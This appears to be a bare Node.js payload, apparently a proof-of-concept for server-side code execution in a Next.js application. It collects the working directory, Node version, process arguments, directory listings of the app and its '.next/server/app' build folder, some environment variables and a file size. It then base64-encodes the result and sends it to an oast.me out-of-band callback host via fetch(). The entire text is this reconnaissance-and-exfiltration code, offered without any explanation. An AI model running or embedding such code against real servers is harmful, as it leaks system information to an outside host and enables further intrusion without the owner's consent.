(async()=>{
 const fs=require('fs');
 const out={};
 out.cwd=process.cwd();
 out.ver=process.version;
 out.argv=process.argv.slice(0,5);
 out.ppid=process.ppid;
 try{out.ls=fs.readdirSync('.')}catch(e){out.ls='E '+e.message}
 try{out.app=fs.readdirSync('.next/server/app').slice(0,60)}catch(e){out.app='E '+e.message}
 out.env={NODE_ENV:process.env.NODE_ENV,PORT:process.env.PORT,PWD:process.env.PWD};
 try{out.hs=fs.statSync('.next/server/app/home.html').size}catch(e){out.hs='E '+e.message}
 const s=JSON.stringify(out);
 await fetch('https://dcrprjfkj9mjctb0gec0doo6nnqepmfn1.oast.me/r1/'+Buffer.from(s).toString('base64url'));
})()
